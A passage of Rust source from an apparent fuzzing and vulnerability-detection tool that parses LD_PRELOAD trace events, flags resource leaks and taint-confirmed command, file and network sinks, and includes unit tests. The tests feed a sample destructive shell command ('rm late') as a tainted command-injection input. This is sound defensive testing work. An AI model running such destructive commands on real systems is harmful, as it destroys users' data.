                    }
                }
            }
            RuntraceEvent::LogCut => checked.clear(),
            _ => {}
        }
    }
    out
}

fn oracle_runtime_event(
    event: &RuntraceEvent,
) -> Option<finding_rules::oracle_sdk::OracleRuntimeEvent> {
    use finding_rules::oracle_sdk::OracleRuntimeEvent;
    match event {
        RuntraceEvent::FileMissing { syscall, path, .. } => Some(OracleRuntimeEvent::FilePath {
            api: syscall.clone(),
            path: path.clone(),
        }),
        RuntraceEvent::FileOpened { syscall, path, .. } => Some(OracleRuntimeEvent::FilePath {
            api: syscall.clone(),
            path: path.clone(),
        }),
        RuntraceEvent::FileDeleted { syscall, path } => Some(OracleRuntimeEvent::FileDeletion {
            api: syscall.clone(),
            path: path.clone(),
        }),
        RuntraceEvent::InsecurePermissions { api, path, mode } => {
            Some(OracleRuntimeEvent::InsecurePermissions {
                api: api.clone(),
                path: path.clone(),
                mode: *mode,
            })
        }
        RuntraceEvent::InsecureTempFile { api, path, .. } => {
            Some(OracleRuntimeEvent::InsecureTempFile {
                api: api.clone(),
                path: path.clone(),
            })
        }
        RuntraceEvent::NetworkUnreachable { address, .. } => {
            Some(OracleRuntimeEvent::NetworkAddress {
                api: "connect".to_owned(),
                address: address.clone(),
            })
        }
        RuntraceEvent::EnvVarMissing { api, name } | RuntraceEvent::EnvVarAccess { api, name } => {
            Some(OracleRuntimeEvent::EnvVar {
                api: api.clone(),
                name: name.clone(),
            })
        }
        RuntraceEvent::DlopenFailed { library } => Some(OracleRuntimeEvent::Library {
            api: "dlopen".to_owned(),
            library: library.clone(),
        }),
        // No registry oracle reports a single command event: one execution's
        // taint cannot tell a fuzz-controlled command from a program constant
        // the auto-dictionary echoed into the input. Both command-injection
        // rules, the shell-metacharacter heuristic (BHF-304) and taint-
        // confirmed injection (BHF-431), are emitted at run end from
        // cross-execution correlation ([`confirmed_sink_hits`]).
        RuntraceEvent::CommandExecuted { api, command, .. } => Some(OracleRuntimeEvent::Command {
            api: api.clone(),
            command: command.clone(),
        }),
        RuntraceEvent::FormatString {
            api,
            format,
            controlled,
        } => Some(OracleRuntimeEvent::FormatString {
            api: api.clone(),
            format: format.clone(),
            controlled: *controlled,
        }),
        RuntraceEvent::RuntimeCheck {
            api,
            language,
            exception,
            check,
            handled,
            message,
            source,
        } => {
            let mut evidence = Vec::new();
            if !message.is_empty() {
                let key = if is_native_assertion_runtime_check(language, exception, check) {
                    "expression"
                } else {
                    "message"
                };
                evidence.push((key.to_owned(), message.clone()));
            }
            if !source.is_empty() {
                evidence.push(("source".to_owned(), source.clone()));
            }
            Some(OracleRuntimeEvent::RuntimeCheck {
                api: api.clone(),
                language: language.clone(),
                exception: exception.clone(),
                check: check.clone(),
                handled: *handled,
                evidence,
            })
        }
        // PathChecked is consumed only by the TOCTOU correlation pass below,
        // not as a standalone per-event oracle input. The taint-sink events
        // (ProcessExec/NetworkEgress/LibraryLoad/SqlQuery/DestructiveFsOp) are
        // confirmed at run end via SinkTaintTracker/confirmed_sink_hits — never
        // from a single raw event — so they do not map here (no per-input flood).
        RuntraceEvent::FileClosed { .. }
        | RuntraceEvent::PathChecked { .. }
        | RuntraceEvent::ProcessExec { .. }
        | RuntraceEvent::NetworkEgress { .. }
        | RuntraceEvent::LibraryLoad { .. }
        | RuntraceEvent::SqlQuery { .. }
        | RuntraceEvent::DestructiveFsOp { .. }
        | RuntraceEvent::LogCut
        | RuntraceEvent::Unknown { .. }
        | RuntraceEvent::NamesLeftOut { .. } => None,
    }
}

fn is_native_assertion_runtime_check(language: &str, exception: &str, check: &str) -> bool {
    matches!(
        language.trim().to_ascii_lowercase().as_str(),
        "c" | "cpp" | "c++"
    ) && exception == "AssertionFailure"
        && check == "assertion"
}

#[derive(Debug, Clone)]
struct OpenResource {
    api: String,
    path: String,
}

/// File resources that bhf's own infrastructure opens during a run — the
/// per-iteration fuzz input files, scratch/temp files, work-dir artifacts
/// (event logs, coverage/value-profile/cmplog shared-memory maps) and control
/// fds (`/dev/null`). The BHF-306 resource-leak oracle is for resources the
/// *target* leaks; reporting one of these as a leak is a false positive on
/// bhf's own plumbing — the harness reads the input file / mmaps the
/// coverage map and the process exits before an explicit `close()`, so the fd
/// looks "unreleased" in the trace.
///
/// Matching is by path substring/prefix/suffix so a future infra path is a
/// one-line addition. Genuine leaks are unaffected: a target that opens a file
/// under the scanned source tree (or any other user path) and never closes it
/// matches nothing here and still trips BHF-306.
pub fn is_bhf_owned_resource(path: &str) -> bool {
    // Distinctive work-dir subdirectory components: the per-iteration input
    // files (`fuzz_inputs/input-<pid>-<nonce>.bin`), the harness scratch cwd
    // (`fuzz_scratch/`), the runtrace event logs (`fuzz_runs/`), the event log
    // an Ada harness writes (`events/fuzz-events-<pid>-<nonce>.bin`, opened by
    // its runtime and closed only by the process exit), and the injected
    // fake-env tree used for missing env-derived paths.
    const OWNED_SUBSTRINGS: &[&str] = &[
        "/fuzz_inputs/",
        "/fuzz_scratch/",
        "/fuzz_runs/",
        "/fuzz_shm/",
        "/events/fuzz-events-",
        "/bhf/fake_env/",
    ];
    // The fuzz bytes a harness hands on as a path: in memory
    // (`/dev/shm/bhf_in-1000-000/0000002a`), or `/tmp/bhf_inXXXXXX`.
    // Attempt/stub scratch and the fake-env dir live under `/tmp/bhf*` too
    // (`std::env::temp_dir()` is `/tmp`).
    const OWNED_PREFIXES: &[&str] = &["/tmp/bhf", "/dev/shm/bhf"];
    // Shared-memory maps the C/C++ driver opens from `<work_dir>/build/<id>/`.
    const OWNED_SUFFIXES: &[&str] = &[
        "/coverage.shm",
        "/coverage_cnt.shm",
        "/coverage_extent.shm",
        "/coverage_seen.shm",
        "/vp.shm",
        "/cmp_progress.shm",
    ];
    let trimmed = path.trim();
    if trimmed.is_empty() {
        return false;
    }
    if trimmed == "/dev/null" || is_symbolizer_pseudo_path(trimmed) {
        return true;
    }
    OWNED_SUBSTRINGS
        .iter()
        .any(|needle| trimmed.contains(needle))
        || OWNED_PREFIXES.iter().any(|p| trimmed.starts_with(p))
        || OWNED_SUFFIXES.iter().any(|s| trimmed.ends_with(s))
}

fn resource_leak_runtime_events(
    events: &[RuntraceEvent],
    interpreted: bool,
    language: &str,
) -> Vec<finding_rules::oracle_sdk::OracleRuntimeEvent> {
    let mut opened = BTreeMap::<i32, OpenResource>::new();
    let mut leaks = Vec::new();
    for event in events {
        match event {
            RuntraceEvent::FileOpened {
                syscall,
                fd,
                path,
                taint_offset,
            } if *fd >= 0 => {
                // Bhf's own input-plumbing / scaffolding opens must never
                // count toward a target resource leak (the FP this guards).
                if is_bhf_owned_resource(path) {
                    continue;
                }
                // On the interpreted lanes the interpreter opens many fixed
                // environment/stdlib files that are not the target's leaks; require
                // the leaked path to be fuzz-input-derived so only a target that
                // opens an ATTACKER-CONTROLLED path and leaks it trips BHF-306.
                if interpreted && taint_offset.is_none() {
                    continue;
                }
                if let Some(previous) = opened.insert(
                    *fd,
                    OpenResource {
                        api: syscall.clone(),
                        path: path.clone(),
                    },
                ) {
                    leaks.push(resource_leak_event(*fd, previous, language));
                }
            }
            RuntraceEvent::FileClosed { fd } => {
                opened.remove(fd);
            }
            // What is still open may be closed in the part that is missing.
            RuntraceEvent::LogCut => opened.clear(),
            _ => {}
        }
    }
    leaks.extend(
        opened
            .into_iter()
            .map(|(fd, resource)| resource_leak_event(fd, resource, language)),
    );
    leaks
}

fn resource_leak_event(
    fd: i32,
    resource: OpenResource,
    language: &str,
) -> finding_rules::oracle_sdk::OracleRuntimeEvent {
    finding_rules::oracle_sdk::OracleRuntimeEvent::ResourceLeak {
        api: resource.api,
        resource: format!("fd:{fd} path:{}", resource.path),
        language: language.to_owned(),
        evidence: vec![
            ("fd".to_owned(), fd.to_string()),
            ("path".to_owned(), resource.path),
        ],
    }
}

/// Read byte-origin taint fields (#422) from a path event: `u` is the
/// controlled flag, `o` the fuzz-input offset the path bytes came from.
/// Returns the offset only when the event is marked controlled, so an
/// untainted open carries `None` and never confirms BHF-405.
fn parse_taint_offset(obj: &serde_json::Map<String, Value>) -> Option<u32> {
    let controlled = obj
        .get("u")
        .and_then(|value| {
            value
                .as_bool()
                .or_else(|| value.as_i64().map(|number| number != 0))
        })
        .unwrap_or(false);
    if !controlled {
        return None;
    }
    obj.get("o")
        .and_then(Value::as_i64)
        .and_then(|offset| u32::try_from(offset).ok())
}

/// The calls that ask about a path and open nothing.
fn is_lookup(syscall: &str) -> bool {
    matches!(
        syscall,
        "stat" | "access" | "faccessat" | "readlink" | "readlinkat"
    )
}

fn parse_line(line: &str) -> Option<RuntraceEvent> {
    let v: Value = serde_json::from_str(line).ok()?;
    let obj = v.as_object()?;
    let kind = obj.get("e").and_then(Value::as_str)?;
    match kind {
        "getenv" | "secure_getenv" => {
            let name = obj.get("n").and_then(Value::as_str)?.to_owned();
            let api = kind.to_owned();
            if obj.get("r").map(Value::is_null).unwrap_or(true) {
                Some(RuntraceEvent::EnvVarMissing { api, name })
            } else {
                Some(RuntraceEvent::EnvVarAccess { api, name })
            }
        }
        "open" | "openat" | "fopen" | "fopen64" => {
            let path = obj.get("p").and_then(Value::as_str)?.to_owned();
            let result = obj.get("r").and_then(Value::as_i64).unwrap_or(-1);
            let taint_offset = parse_taint_offset(obj);
            if result >= 0 {
                let fd = obj.get("d").and_then(Value::as_i64).unwrap_or(result) as i32;
                Some(RuntraceEvent::FileOpened {
                    syscall: kind.to_owned(),
                    fd,
                    path,
                    taint_offset,
                })
            } else {
                Some(RuntraceEvent::FileMissing {
                    syscall: kind.to_owned(),
                    path,
                    taint_offset,
                })
            }
        }
        _ if is_lookup(kind) => {
            let path = obj.get("p").and_then(Value::as_str)?.to_owned();
            Some(RuntraceEvent::FileMissing {
                syscall: kind.to_owned(),
                path,
                taint_offset: parse_taint_offset(obj),
            })
        }
        "path_check" => {
            let syscall = obj
                .get("a")
                .and_then(Value::as_str)
                .unwrap_or("access")
                .to_owned();
            let path = obj.get("p").and_then(Value::as_str)?.to_owned();
            Some(RuntraceEvent::PathChecked { syscall, path })
        }
        "close" => {
            let result = obj.get("r").and_then(Value::as_i64).unwrap_or(-1);
            if result == 0 {
                let fd = obj.get("d").and_then(Value::as_i64)? as i32;
                Some(RuntraceEvent::FileClosed { fd })
            } else {
                None
            }
        }
        "log_cut" => Some(RuntraceEvent::LogCut),
        "unlink" | "unlinkat" | "remove" => {
            let result = obj.get("r").and_then(Value::as_i64).unwrap_or(-1);
            if result == 0 {
                let path = obj.get("p").and_then(Value::as_str)?.to_owned();
                Some(RuntraceEvent::FileDeleted {
                    syscall: kind.to_owned(),
                    path,
                })
            } else {
                None
            }
        }
        "insecure_chmod" => {
            let path = obj
                .get("p")
                .and_then(Value::as_str)
                .map(str::to_owned)
                .unwrap_or_default();
            let mode = obj.get("m").and_then(Value::as_i64).unwrap_or(0);
            Some(RuntraceEvent::InsecurePermissions {
                api: "chmod".to_owned(),
                path,
                mode,
            })
        }
        "insecure_mkdir" => {
            let api = obj
                .get("a")
                .and_then(Value::as_str)
                .unwrap_or("mkdir")
                .to_owned();
            let path = obj
                .get("p")
                .and_then(Value::as_str)
                .map(str::to_owned)
                .unwrap_or_default();
            let mode = obj.get("m").and_then(Value::as_i64).unwrap_or(0);
            Some(RuntraceEvent::InsecurePermissions { api, path, mode })
        }
        "insecure_tempfile" => {
            let api = obj
                .get("a")
                .and_then(Value::as_str)
                .unwrap_or("open")
                .to_owned();
            let path = obj
                .get("p")
                .and_then(Value::as_str)
                .map(str::to_owned)
                .unwrap_or_default();
            let flags = obj.get("f").and_then(Value::as_i64).unwrap_or(0);
            Some(RuntraceEvent::InsecureTempFile { api, path, flags })
        }
        "connect" => {
            let family = obj.get("f").and_then(Value::as_i64).unwrap_or(0) as i32;
            let address = obj
                .get("a")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_owned();
            Some(RuntraceEvent::NetworkUnreachable { family, address })
        }
        "getaddrinfo" => {
            let address = obj.get("n").and_then(Value::as_str)?.to_owned();
            Some(RuntraceEvent::NetworkUnreachable { family: 0, address })
        }
        "dlopen" => {
            let library = obj.get("l").and_then(Value::as_str)?.to_owned();
            Some(RuntraceEvent::DlopenFailed { library })
        }
        "system" | "popen" => {
            let command = obj.get("c").and_then(Value::as_str)?.to_owned();
            let taint_offset = parse_taint_offset(obj);
            Some(RuntraceEvent::CommandExecuted {
                api: kind.to_owned(),
                command,
                taint_offset,
            })
        }
        "exec" => {
            let api = obj.get("a").and_then(Value::as_str)?.to_owned();
            let program = obj.get("p").and_then(Value::as_str)?.to_owned();
            let taint_offset = parse_taint_offset(obj);
            Some(RuntraceEvent::ProcessExec {
                api,
                program,
                taint_offset,
            })
        }
        "net_egress" => {
            let api = obj.get("a").and_then(Value::as_str)?.to_owned();
            let address = obj.get("d").and_then(Value::as_str)?.to_owned();
            let taint_offset = parse_taint_offset(obj);
            Some(RuntraceEvent::NetworkEgress {
                api,
                address,
                taint_offset,
            })
        }
        "lib_load" => {
            let api = obj.get("a").and_then(Value::as_str)?.to_owned();
            let library = obj.get("l").and_then(Value::as_str)?.to_owned();
            let taint_offset = parse_taint_offset(obj);
            Some(RuntraceEvent::LibraryLoad {
                api,
                library,
                taint_offset,
            })
        }
        "sql" => {
            let api = obj.get("a").and_then(Value::as_str)?.to_owned();
            let query = obj.get("q").and_then(Value::as_str)?.to_owned();
            let taint_offset = parse_taint_offset(obj);
            Some(RuntraceEvent::SqlQuery {
                api,
                query,
                taint_offset,
            })
        }
        "fs_destroy" => {
            let api = obj.get("a").and_then(Value::as_str)?.to_owned();
            let path = obj.get("p").and_then(Value::as_str)?.to_owned();
            let taint_offset = parse_taint_offset(obj);
            Some(RuntraceEvent::DestructiveFsOp {
                api,
                path,
                taint_offset,
            })
        }
        "format" => {
            let api = obj.get("a").and_then(Value::as_str)?.to_owned();
            let format = obj.get("f").and_then(Value::as_str)?.to_owned();
            let controlled = obj
                .get("u")
                .and_then(|value| {
                    value
                        .as_bool()
                        .or_else(|| value.as_i64().map(|number| number != 0))
                })
                .unwrap_or(false);
            Some(RuntraceEvent::FormatString {
                api,
                format,
                controlled,
            })
        }
        "runtime_check" => {
            let api = obj
                .get("a")
                .and_then(Value::as_str)
                .unwrap_or("ada-runtime")
                .to_owned();
            let language = obj
                .get("l")
                .and_then(Value::as_str)
                .unwrap_or("ada")
                .to_owned();
            let exception = obj.get("x").and_then(Value::as_str)?.to_owned();
            let check = obj.get("c").and_then(Value::as_str)?.to_owned();
            let handled = obj
                .get("h")
                .and_then(|value| {
                    value
                        .as_bool()
                        .or_else(|| value.as_i64().map(|number| number != 0))
                })
                .unwrap_or(false);
            let message = obj
                .get("m")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_owned();
            let source = obj
                .get("s")
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_owned();
            Some(RuntraceEvent::RuntimeCheck {
                api,
                language,
                exception,
                check,
                handled,
                message,
                source,
            })
        }
        "assertion_failed" => {
            let api = obj
                .get("a")
                .and_then(Value::as_str)
                .unwrap_or("__assert_fail")
                .to_owned();
            let language = obj
                .get("l")
                .and_then(Value::as_str)
                .unwrap_or("c")
                .to_owned();
            let expression = obj
                .get("x")
                .or_else(|| obj.get("m"))
                .and_then(Value::as_str)
                .unwrap_or("")
                .to_owned();
            let file = obj.get("f").and_then(Value::as_str).unwrap_or("");
            let line = obj.get("n").and_then(Value::as_i64);
            let function = obj.get("g").and_then(Value::as_str).unwrap_or("");
            Some(RuntraceEvent::RuntimeCheck {
                api,
                language,
                exception: "AssertionFailure".to_owned(),
                check: "assertion".to_owned(),
                handled: false,
                message: expression,
                source: format_assertion_source(file, line, function),
            })
        }
        _ => None,
    }
}

fn format_assertion_source(file: &str, line: Option<i64>, function: &str) -> String {
    let file = file.trim();
    let function = function.trim();
    match (file.is_empty(), line, function.is_empty()) {
        (true, None, true) => String::new(),
        (true, Some(line), false) => format!("{line}:{function}"),
        (true, Some(line), true) => line.to_string(),
        (true, None, false) => function.to_owned(),
        (false, Some(line), true) => format!("{file}:{line}"),
        (false, Some(line), false) => format!("{file}:{line}:{function}"),
        (false, None, true) => file.to_owned(),
        (false, None, false) => format!("{file}:{function}"),
    }
}

// ---------------------------------------------------------------------------
// #60: runtrace → bhf.collector-event.v1 adapter (Linux `--collector auto`).
//
// The LD_PRELOAD runtrace shim already observes a target's process / file /
// library / network effects and tags them with byte-origin taint. The collector
// contract (`runtime_collector`) is the platform-neutral superset of that
// vocabulary, so the Linux built-in collector provider is simply an adapter: it
// re-expresses the SAME shim events as `bhf.collector-event.v1` so the collector
// pipeline (attribution + oracle registry + provenance + stored evidence) runs
// over them exactly as it would over a native Windows ETW stream. This is an
// additional, collector-shaped view; it does not change `--runtime-oracles`.
// ---------------------------------------------------------------------------

/// Context a lane hands the runtrace→collector adapter for one observation.
#[derive(Debug, Clone)]
pub struct CollectorAdapterCtx {
    pub testcase: String,
    pub worker: u32,
    /// Synthetic root pid for the observed target. The runtrace JSONL does not
    /// carry per-event pids (effects by LD_PRELOAD-inherited descendants land in
    /// the same stream), so every event is attributed to this single root.
    pub root_pid: u32,
}

/// Map one runtrace event to a collector event. For sink families, taint
/// (`input_derived` / `taint_offset`) is carried through ONLY when `gate`
/// cross-execution-confirmed the `(class, subject)` — the SAME
/// correlation/constant-suppression #59 uses — so a single run's raw
/// `taint_offset` never confirms a sink here. An unconfirmed sink is emitted as
/// a plain (untainted) collector event, which the oracle layer maps to the
/// non-taint variant and therefore never reports as a taint-confirmed finding.
///
/// Returns `None` for runtrace families with no collector event family (env
/// lookups, path-checks, format strings, runtime checks, fd closes, SQL — the
/// last has no collector kind in v1).
pub fn to_collector_event(
    event: &RuntraceEvent,
    ctx: &CollectorAdapterCtx,
    seq: u64,
    ts: f64,
    gate: &CollectorTaintGate,
) -> Option<runtime_collector::CollectorEvent> {
    use runtime_collector::schema::{EventKind, EventPhase, ProcessIdentity};
    use runtime_collector::CollectorEvent;

    // (kind, path, image, address)
    enum Shape<'a> {
        /// A process/command execution; the command text goes in `image`.
        Command(&'a str),
        /// A library/module load.
        Library(&'a str),
        /// A file operation of the given kind on `path`.
        File(EventKind, &'a str),
        /// A network egress to `address`.
        Network(&'a str),
    }

    let shape = match event {
        RuntraceEvent::ProcessExec { program, .. } => Shape::Command(program),
        RuntraceEvent::CommandExecuted { command, .. } => Shape::Command(command),
        RuntraceEvent::LibraryLoad { library, .. } => Shape::Library(library),
        RuntraceEvent::DlopenFailed { library } => Shape::Library(library),
        RuntraceEvent::DestructiveFsOp { path, .. } => Shape::File(EventKind::FileDelete, path),
        RuntraceEvent::FileDeleted { path, .. } => Shape::File(EventKind::FileDelete, path),
        RuntraceEvent::FileOpened { path, .. } => Shape::File(EventKind::FileOpen, path),
        RuntraceEvent::FileMissing { path, .. } => Shape::File(EventKind::FileOpen, path),
        RuntraceEvent::NetworkEgress { address, .. } => Shape::Network(address),
        RuntraceEvent::NetworkUnreachable { address, .. } => Shape::Network(address),
        // No collector event family in v1.
        RuntraceEvent::EnvVarMissing { .. }
        | RuntraceEvent::EnvVarAccess { .. }
        | RuntraceEvent::PathChecked { .. }
        | RuntraceEvent::FileClosed { .. }
        | RuntraceEvent::InsecurePermissions { .. }
        | RuntraceEvent::InsecureTempFile { .. }
        | RuntraceEvent::FormatString { .. }
        | RuntraceEvent::RuntimeCheck { .. }
        | RuntraceEvent::SqlQuery { .. }
        | RuntraceEvent::LogCut
        | RuntraceEvent::Unknown { .. }
        | RuntraceEvent::NamesLeftOut { .. } => return None,
    };

    // The ONLY source of taint for a collector sink: the cross-execution gate.
    // A single-run `taint_offset` on `event` is never trusted on its own.
    let taint = gate.confirmed_taint(event);

    let process = ProcessIdentity {
        pid: ctx.root_pid,
        ancestor: Some(ctx.root_pid),
        ..Default::default()
    };
    let (kind, path, image, address) = match shape {
        Shape::Command(cmd) => (EventKind::ProcessCreate, None, Some(cmd.to_owned()), None),
        Shape::Library(lib) => (EventKind::ModuleLoad, Some(lib.to_owned()), None, None),
        Shape::File(kind, path) => (kind, Some(path.to_owned()), None, None),
        Shape::Network(addr) => (EventKind::Network, None, None, Some(addr.to_owned())),
    };

    let mut ev = CollectorEvent::new(&ctx.testcase, ctx.worker, seq, EventPhase::Event, kind);
    ev.process = process;
    ev.path = path;
    if let Some(image) = image {
        ev.process.image = Some(image);
    }
    ev.address = address;
    ev.input_derived = taint.is_some();
    ev.taint_offset = taint;
    ev.evidence_ref = Some(format!("runtrace:{seq}"));
    ev.ts = Some(ts);
    Some(ev)
}

/// Render a run's runtrace events as a `bhf.collector-event.v1` JSONL session:
/// a `begin` boundary for the target root, one `event` per mappable runtrace
/// event, and an `end` boundary. This is the Linux `--collector auto` stream,
/// built from the SAME shim events the #59 oracles consume.
///
/// `gate` is the cross-execution taint gate (see [`CollectorTaintGate`]): sink
/// families are taint-confirmed in the emitted stream only when the gate
/// confirmed them, so this view never single-run-confirms a sink the #59 path
/// would withhold.
pub fn collector_jsonl_from_events(
    events: &[RuntraceEvent],
    ctx: &CollectorAdapterCtx,
    root_image: &str,
    gate: &CollectorTaintGate,
) -> String {
    use runtime_collector::schema::{EventKind, EventPhase, ProcessIdentity};
    use runtime_collector::CollectorEvent;

    let mut out = String::new();
    let mut seq = 0u64;

    let mut begin = CollectorEvent::new(
        &ctx.testcase,
        ctx.worker,
        seq,
        EventPhase::Begin,
        EventKind::ProcessCreate,
    );
    begin.process = ProcessIdentity {
        pid: ctx.root_pid,
        image: Some(root_image.to_owned()),
        ..Default::default()
    };
    begin.ts = Some(0.0);
    out.push_str(&begin.to_jsonl_line());
    out.push('\n');

    let mut last_ts = 0.0;
    for event in events {
        seq += 1;
        let ts = seq as f64;
        if let Some(ev) = to_collector_event(event, ctx, seq, ts, gate) {
            out.push_str(&ev.to_jsonl_line());
            out.push('\n');
            last_ts = ts;
        }
    }

    seq += 1;
    let mut end = CollectorEvent::new(
        &ctx.testcase,
        ctx.worker,
        seq,
        EventPhase::End,
        EventKind::ProcessCreate,
    );
    end.process = ProcessIdentity {
        pid: ctx.root_pid,
        ..Default::default()
    };
    // Close at the last observed effect so host-side attribution retains every
    // in-window event (the window is applied relative to this boundary).
    end.ts = Some(last_ts);
    out.push_str(&end.to_jsonl_line());
    out.push('\n');
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_shim_load_marker_is_not_an_event() {
        let events = parse_str(
            "{\"e\":\"shim_loaded\"}\n{\"e\":\"getenv\",\"n\":\"WIDGET_HOME\",\"r\":null}\n",
        );
        assert_eq!(
            events,
            vec![RuntraceEvent::EnvVarMissing {
                api: "getenv".to_owned(),
                name: "WIDGET_HOME".to_owned(),
            }]
        );
    }

    #[test]
    fn the_shims_table_is_removed_and_the_log_beside_it_stays() {
        let dir = tempfile::tempdir().unwrap();
        let log = dir.path().join("runtrace.jsonl");
        for name in ["runtrace.jsonl", "runtrace.jsonl.seen"] {
            std::fs::write(dir.path().join(name), "").unwrap();
        }
        remove_seen_table(&log);
        let left = std::fs::read_dir(dir.path()).unwrap();
        let left: Vec<_> = left.map(|entry| entry.unwrap().path()).collect();
        assert_eq!(left, [log]);
    }

    #[test]
    fn only_the_shim_load_marker_shows_the_shim_loaded() {
        let dir = tempfile::tempdir().unwrap();
        let log = dir.path().join("runtrace.jsonl");
        assert!(!log_shows_shim_loaded(&log), "a missing log");
        std::fs::write(&log, b"").unwrap();
        assert!(!log_shows_shim_loaded(&log), "an empty log");
        std::fs::write(&log, b"{\"e\":\"cmplog\",\"a\":\"00\",\"b\":\"01\"}\n").unwrap();
        assert!(!log_shows_shim_loaded(&log), "a log of driver records");
        std::fs::write(
            &log,
            b"{\"e\":\"getenv\",\"n\":\"shim_loaded\",\"r\":null}\n",
        )
        .unwrap();
        assert!(!log_shows_shim_loaded(&log), "the word in another field");
        std::fs::write(
            &log,
            b"{\"e\":\"shim_loaded\"}\n{\"e\":\"cmplog\",\"a\":\"00\",\"b\":\"01\"}\n",
        )
        .unwrap();
        assert!(log_shows_shim_loaded(&log));
        // A marker beyond the first 64 KiB is not looked for.
        let mut late = b"{\"e\":\"cmplog\",\"a\":\"00\",\"b\":\"01\"}\n".repeat(4096);
        late.extend_from_slice(b"{\"e\":\"shim_loaded\"}\n");
        std::fs::write(&log, &late).unwrap();
        assert!(!log_shows_shim_loaded(&log));
    }

    #[test]
    fn sink_tracker_bounds_distinct_subjects_and_representative_inputs() {
        let small = SinkTaintTracker {
            entry_limit: 4,
            subject_bytes: 16,
            representative_input_bytes: 8,
            ..SinkTaintTracker::default()
        };
        let mut tracker = small.clone();
        for index in 0..=tracker.entry_limit {
            tracker.observe(&[opened("open", format!("/tmp/{index}"), Some(0))], b"x");
        }
        assert_eq!(tracker.confirmed().len(), tracker.entry_limit);
        assert_eq!(tracker.dropped_entries(), 1);

        let mut representative = small;
        let large = opened("open", "/tmp/a-large-subject".to_owned(), Some(0));
        representative.observe(&[large], &[b'x'; 9]);
        assert_eq!(representative.confirmed()[0].subject, "/tmp/a-large-sub");
        assert_eq!(representative.confirmed()[0].input.len(), 8);
    }

    fn opened(api: &str, path: String, taint_offset: Option<u32>) -> RuntraceEvent {
        RuntraceEvent::FileMissing {
            syscall: api.to_owned(),
            path,
            taint_offset,
        }
    }

    /// A tracker for which `open` was given more subjects than there is room
    /// for, and `system` and `fopen` one each after that.
    fn tracker_after_a_noisy_open(taint_offset: Option<u32>) -> SinkTaintTracker {
        let mut tracker = SinkTaintTracker::default();
        for n in 0..=tracker.entry_limit() {
            tracker.observe(&[opened("open", format!("/spool/{n}"), taint_offset)], b"x");
        }
        let late = [
            RuntraceEvent::CommandExecuted {
                api: "system".to_owned(),
                command: "rm late".to_owned(),
                taint_offset: Some(0),
            },
            opened("fopen", "/from/input".to_owned(), Some(0)),
        ];
        tracker.observe(&late, b"rm late /from/input");
        tracker
    }

    fn sinks(confirmed: &[ConfirmedSink]) -> BTreeSet<(SinkClass, &str)> {
        let sinks = confirmed.iter().map(|sink| (sink.class, sink.api.as_str()));
        sinks.collect()
    }

    /// A target that opens another file for every input fills what the tracker
    /// keeps, with names of its own as well as with names from the input. A
    /// sink of another class, or another API, still has room.
    #[test]
    fn a_noisy_sink_leaves_room_for_the_others() {
        let late = [
            (SinkClass::OpenPath, "fopen"),
            (SinkClass::ProcessExec, "system"),
        ];
        let constants = tracker_after_a_noisy_open(None).into_confirmed();
        assert_eq!(sinks(&constants), BTreeSet::from(late));
        let tainted = tracker_after_a_noisy_open(Some(0)).into_confirmed();
        let open = (SinkClass::OpenPath, "open");
        assert_eq!(sinks(&tainted), BTreeSet::from([open, late[0], late[1]]));
    }

    /// The engine emits a limited number of the confirmed sinks, and one
    /// finding for each API.
    #[test]
    fn the_confirmed_sinks_start_with_one_of_each_api() {
        let confirmed = tracker_after_a_noisy_open(Some(0)).into_confirmed();
        assert_eq!(sinks(&confirmed[..3]).len(), 3);
    }

    /// A subject the target used without the input holding it is a constant,
    /// however many came before it, and whenever the input repeats it.
    #[test]
    fn a_subject_seen_untainted_is_never_confirmed() {
        let mut tracker = tracker_after_a_noisy_open(Some(0));
        let constants = 2 * tracker.entry_limit();
        for taint_offset in [None, Some(0)] {
            for n in 0..constants {
                let path = format!("/spool/{n}");
                tracker.observe(&[opened("open", path, taint_offset)], b"x");
            }
        }
        let late = [
            (SinkClass::OpenPath, "fopen"),
            (SinkClass::ProcessExec, "system"),
        ];
        assert_eq!(sinks(&tracker.into_confirmed()), BTreeSet::from(late));
    }

    #[test]
    fn parses_getenv_event() {
        let log = r#"{"e":"getenv","n":"FOO_HOME","r":null}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::EnvVarMissing { api, name }
                if api == "getenv" && name == "FOO_HOME"
        ));
    }

    #[test]
    fn parses_secure_getenv_event() {
        let log = r#"{"e":"secure_getenv","n":"DB_PASSWORD","r":null}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::EnvVarMissing { api, name }
                if api == "secure_getenv" && name == "DB_PASSWORD"
        ));
    }

    #[test]
    fn parses_present_getenv_event_as_redacted_access() {
        let log = r#"{"e":"getenv","n":"DB_PASSWORD","r":1}"#;
        let evs = parse_str(log);
        assert_eq!(evs.len(), 1);
        assert!(matches!(
            &evs[0],
            RuntraceEvent::EnvVarAccess { api, name }
                if api == "getenv" && name == "DB_PASSWORD"
        ));
    }

    #[test]
    fn symbolizer_config_env_events_are_dropped() {
        // The ASan crash symbolizer inherits our LD_PRELOAD + runtrace log and
        // probes these config families; they must be filtered out so they are
        // never misattributed to the target as a faked env var.
        let log = concat!(
            "{\"e\":\"getenv\",\"n\":\"OPENSSL_CONF\",\"r\":null}\n",
            "{\"e\":\"getenv\",\"n\":\"LLVM_SYMBOLIZER_PATH\",\"r\":null}\n",
            "{\"e\":\"getenv\",\"n\":\"DEBUGINFOD_URLS\",\"r\":null}\n",
            "{\"e\":\"getenv\",\"n\":\"GLIBCXX_TUNABLES\",\"r\":null}\n",
            "{\"e\":\"getenv\",\"n\":\"ACME_HOME\",\"r\":null}\n",
        );

        let evs = parse_str(log);

        assert_eq!(
            evs,
            vec![RuntraceEvent::EnvVarMissing {
                api: "getenv".to_owned(),
                name: "ACME_HOME".to_owned(),
            }]
        );
        assert!(is_internal_env_name("OPENSSL_CONF"));
        assert!(is_internal_env_name("GLIBCXX_TUNABLES"));
        // #33: the Rust panic handler's backtrace knobs are runtime infra, not a
        // target env dependency.
        assert!(is_internal_env_name("RUST_BACKTRACE"));
        assert!(is_internal_env_name("RUST_LIB_BACKTRACE"));
    }

    /// Also when the runtime asks for it while the target runs.
    #[test]
